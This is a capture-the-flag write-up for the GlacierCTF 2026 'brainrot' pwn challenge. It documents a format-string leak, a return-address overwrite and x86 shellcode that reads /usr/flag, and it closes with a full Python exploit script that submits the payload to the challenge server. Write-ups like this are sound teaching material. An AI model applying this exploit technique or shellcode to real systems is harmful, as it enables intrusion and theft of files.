# brainrot

**GlacierCTF 2026**

**Category:** Pwn / Binary Exploitation  
**Challenge:** brainrot

### Overview

The challenge ships a custom environment built around a Brainfuck program and a small operating-system image. Its handout contains a runner (`run.sh`), a sample Brainfuck source (`bf.c`), a compiled program (`bf.sweb`), and a compressed virtual disk (`brainrot.vmdk.gz`). The deployed service accepts a base64-encoded program after a Hashcash proof of work.

My goal was to exploit the unsafe formatting path, redirect execution, and read `/usr/flag` inside the challenge environment. The local image contained a placeholder flag, which let me validate the exploit before running it remotely.

The exploitation chain is:

```text
Brainfuck program + attacker-controlled input
    → trigger unsafe printf-style formatting
    → leak stack addresses through %p
    → control the saved return address
    → redirect execution into attacker-controlled stack bytes
    → execute x86 shellcode for open/read/write
    → read /usr/flag in the remote instance
    → recover the flag
```

### Handout and execution environment

I unpacked the challenge handout into `./handout/` and ran my local tests with `./run.sh` from that directory. I used this Brainfuck program:

```brainfuck
,[.,]
```

This short program repeatedly reads and outputs characters. In the vulnerable environment, its accompanying attacker-controlled data reaches an unsafe formatting path, permitting a format-string leak and ultimately a crafted stack layout.

I connected to the challenge service at:

```text
challs.glacierctf.com:13370
```

The service required a Hashcash proof of work before accepting the base64-encoded payload at the `program> ` prompt.

### Leaking the process stack

I began by sending repeated `%p` specifiers to inspect the values consumed by the vulnerable formatting routine. I generated a local probe with:

```python
from pathlib import Path
Path('/tmp/brainrot-leak').write_bytes(b',[.,]\n' + b'%p|' * 11 + b'\n')
```

I ran it with:

```bash
cd ./handout
timeout 30s ./run.sh /tmp/brainrot-leak 2>&1 | grep -a 'Syscall::write:'
```

The output was:

```text
0x6|0x5b|0x0|0x21|0x5|0x0|0x0|0x7ffffffffff0|0x0|0x0|0x8001b9c|
```

The leak exposed a stack-related address, `0x7ffffffffff0`, and a program address, `0x8001b9c`. The stack layout remained stable across my local tests, giving me a concrete target for a return-address overwrite in this environment.

### Gaining instruction-pointer control

My first control-flow probe reached a `ret` gadget at `0x8003338`, followed by an attempted return to address zero. That showed I could influence the saved control-flow data.

I then placed an `INT3` byte (`0xCC`) in the controlled input and redirected the saved return address to `0x7fffffffff97`:

```python
from pathlib import Path

buf = b'%255p%200p' + b'\xcc' + b'A' * 32
buf += (0x7fffffffff97).to_bytes(6, 'little')
Path('/tmp/brainrot-nx').write_bytes(b',[.,]\n' + buf + b'\n')
```

The local CPU diagnostic showed:

```text
[CPU_ERROR  ]#GF: General Protection Fault
... rip: 0x7fffffffff97 ...
```

`RIP` reached the stack address I chose. The CPU reported a general-protection fault, not a breakpoint trap, so I treated this as evidence of instruction-pointer control rather than evidence that `INT3` had executed. The following file-read test demonstrated execution of the stack-resident payload.

### Building the file-read payload

I built a 79-byte x86 payload using the challenge's `int 0x80` syscall interface. It opened `/usr/flag`, read up to 128 bytes, and wrote the result to standard output. In the local trace, I observed syscall numbers 5 (`open`), 3 (`read`), and 4 (`write`).

I arranged the payload as follows:

```text
,[.,]\n
    ↓
%255p%113p
    ↓
79-byte open/read/write shellcode
    ↓
'A' padding to bring the shellcode-plus-padding region to 120 bytes
    ↓
6-byte little-endian overwrite: 0x7fffffffff40
    ↓
newline
```

I checked the shellcode for `0x00`, `0x0a`, and `0x25` (NUL, newline, and `%`), because those bytes would interfere with the input or formatting path. A six-byte overwrite was enough to redirect the return address while preserving its upper bytes in this environment.

### Local validation

I saved the assembled payload as `/tmp/brainrot-exp` and tested it with the supplied runner:

```bash
cd ./handout
timeout 25s ./run.sh /tmp/brainrot-exp > /tmp/brainrot-exp.log 2>&1
grep -aE 'Syscall::write:|Syscall [345] called|gctf\{' /tmp/brainrot-exp.log | tail -20
```

The trace showed the expected file-access sequence:

```text
[SYSCALL    ]Syscall 5 called with arguments ...
[SYSCALL    ]Syscall 3 called with arguments 5 ... 128 ...
[SYSCALL    ]Syscall 4 called with arguments 1 ... 35 ...
[SYSCALL    ]Syscall::write: gctf{fake_flag_solve_on_the_remote}
```

This was the **local placeholder flag**, not the remote result. It confirmed that my shellcode could open and print the target file inside the emulated environment.

### Exploit flow

1. I unpacked the handout and tested the Brainfuck input `,[.,]` with the local runner.
2. I used `%p` format specifiers to leak stack and program addresses.
3. I tested control of the saved return address, first through a `ret` gadget and then by redirecting `RIP` to a chosen stack address.
4. I assembled 79 bytes of x86 shellcode to open, read, and write `/usr/flag`.
5. I combined the formatting prefix, shellcode, padding, and six-byte return-address overwrite into one payload.
6. I confirmed that the payload printed the placeholder flag locally.
7. I completed the remote Hashcash challenge and submitted the base64-encoded payload.
8. I recovered the real `gctf{...}` flag from the remote output.

### Complete exploit

The following Python exploit combines payload construction, optional local testing, Hashcash handling, and remote submission. It uses Python's standard library and the `hashcash` command-line utility. Remote execution depends on the challenge service still being available.

To reproduce the exploit, save the code as `exploit.py` and run `python3 exploit.py` with `hashcash` installed. For the local runner, place the official challenge handout in `./handout/` alongside the script and run `python3 exploit.py --local` from that directory.

```python
import base64
import re
import socket
import subprocess
import sys
from pathlib import Path

HOST = "challs.glacierctf.com"
PORT = 13370
HANDOUT = Path("./handout").resolve()

SHELLCODE = bytes.fromhex("""
31 c0 b0 67 50
48 b8 2f 75 73 72 2f 66 6c 61 50
48 89 e3 31 c9 ff c1 31 c0 b0 05 cd 80
89 c3 48 83 ec 70 48 83 ec 70 48 83 ec 70
48 89 e1 31 d2 b2 80 31 c0 b0 03 cd 80
89 c2 48 89 e1 31 db ff c3 31 c0 b0 04 cd 80
31 db 31 c0 ff c0 cd 80
""")


def build_payload():
    assert len(SHELLCODE) == 79
    assert not any(byte in SHELLCODE for byte in (0, 10, 37))
    data = b"%255p%113p" + SHELLCODE
    data += b"A" * (120 - len(SHELLCODE))
    data += (0x7FFFFFFFFF40).to_bytes(8, "little")[:6]
    return b",[.,]\n" + data + b"\n"


def receive_until(sock, marker):
    result = b""
    while marker not in result:
        chunk = sock.recv(4096)
        if not chunk:
            raise RuntimeError(
                f"Connection closed before {marker!r}: {result[-500:]!r}"
            )
        result += chunk
    return result


def run_remote(payload):
    with socket.create_connection((HOST, PORT), timeout=20) as sock:
        prompt = receive_until(sock, b"Hashcash token:")
        match = re.search(rb"hashcash -mb(\d+) -r (\S+)", prompt)
        if match is None:
            raise RuntimeError(f"Unexpected PoW prompt: {prompt!r}")

        bits, resource = (field.decode() for field in match.groups())
        print(f"Hashcash difficulty: {bits} bits", flush=True)
        stamp = subprocess.check_output(
            ["hashcash", "-mb" + bits, "-r", resource],
            stderr=subprocess.DEVNULL,
        ).strip()
        sock.sendall(stamp + b"\n")

        receive_until(sock, b"program> ")
        sock.sendall(base64.b64encode(payload) + b"\n")
        sock.settimeout(180)

        received = b""
        while True:
            try:
                chunk = sock.recv(65536)
            except socket.timeout:
                raise RuntimeError(
                    f"Timed out while waiting for the flag: {received[-1000:]!r}"
                )
            if not chunk:
                break
            received = (received + chunk)[-16384:]
            match = re.search(rb"gctf\{[^}\r\n]+\}", received)
            if match:
                print("Flag:", match.group().decode())
                return
        raise RuntimeError(f"Flag not found: {received[-2000:]!r}")


def run_local(payload):
    if not (HANDOUT / "run.sh").exists():
        raise FileNotFoundError(f"Missing local runner: {HANDOUT / 'run.sh'}")
    path = Path("/tmp/brainrot-exp")
    path.write_bytes(payload)
    print(f"Wrote {path} ({len(payload)} bytes)")
    try:
        result = subprocess.run(
            ["./run.sh", str(path)], cwd=HANDOUT,
            stdout=subprocess.PIPE, stderr=subprocess.STDOUT,
            timeout=25, check=False,
        )
        output = result.stdout.decode("latin-1", errors="replace")
    except subprocess.TimeoutExpired as exc:
        output = (exc.stdout or b"").decode("latin-1", errors="replace")
    for line in output.splitlines():
        if "Syscall::write:" in line or "fake_flag" in line:
            print(line)


if __name__ == "__main__":
    payload = build_payload()
    if "--local" in sys.argv:
        run_local(payload)
    else:
        run_remote(payload)
```

My local test printed:

```text
gctf{fake_flag_solve_on_the_remote}
```

I then ran the exploit against the remote service, recovered the real flag, and submitted it successfully.

### Flag

```text
gctf{f4k3_f0rm4t_5tr1ng_1nj3ct10n_ee15c62b5}
```

### Takeaway

The critical weakness was unsafe formatting of attacker-controlled input in the custom execution environment. The `%p` leak exposed usable addresses, the overwrite redirected `RIP` into controlled stack memory, and the shellcode used the environment's syscall interface to read `/usr/flag`. Testing against the local placeholder let me verify the full file-read path before using the same payload remotely.
